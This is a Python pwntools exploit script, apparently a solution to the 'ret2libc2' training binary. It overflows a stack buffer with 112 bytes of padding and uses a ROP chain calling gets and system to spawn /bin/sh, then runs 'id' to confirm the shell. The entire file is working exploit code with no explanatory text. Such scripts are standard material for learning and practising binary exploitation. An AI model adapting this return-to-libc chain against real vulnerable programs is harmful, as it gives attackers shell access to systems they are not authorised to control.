#!/usr/bin/env python3
from pwn import *
import time

context(arch="i386", os="linux", log_level="info")

OFFSET = 112
GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX = 0x0804843D
BUF2 = 0x0804A080

payload = b"A" * OFFSET
payload += p32(GETS_PLT) + p32(POP_EBX) + p32(BUF2)
payload += p32(SYSTEM_PLT) + p32(0xDEADBEEF) + p32(BUF2)

p = process("../run/ret2libc2")
p.recvuntil(b"think ?")
p.sendline(payload)
p.sendline(b"/bin/sh")
time.sleep(0.8)
p.sendline(b"echo RET2LIBC2_OK; id; exit")
print(p.recvall(timeout=3).decode(errors="replace"))
